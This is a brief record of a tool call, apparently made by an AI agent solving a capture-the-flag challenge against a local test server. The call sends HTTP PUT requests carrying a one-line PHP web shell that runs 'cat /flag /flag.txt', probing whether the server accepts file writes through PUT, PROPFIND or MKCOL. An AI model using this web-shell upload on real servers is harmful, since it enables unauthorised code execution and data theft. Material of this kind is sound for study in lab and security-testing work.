# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 探测PUT/PROPFIND/MKCOL是否可写入文件","directly_call_identifier":"put_propfind_mkcol_write_probes","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32798","body":"\u003c?php system('cat /flag /flag.txt 2\u003e\u00261'); ?\u003e","concurrent":5,"delay-seconds":0,"https":"auto","max-body-size":2048,"method":"PUT","timeout":10}}
```

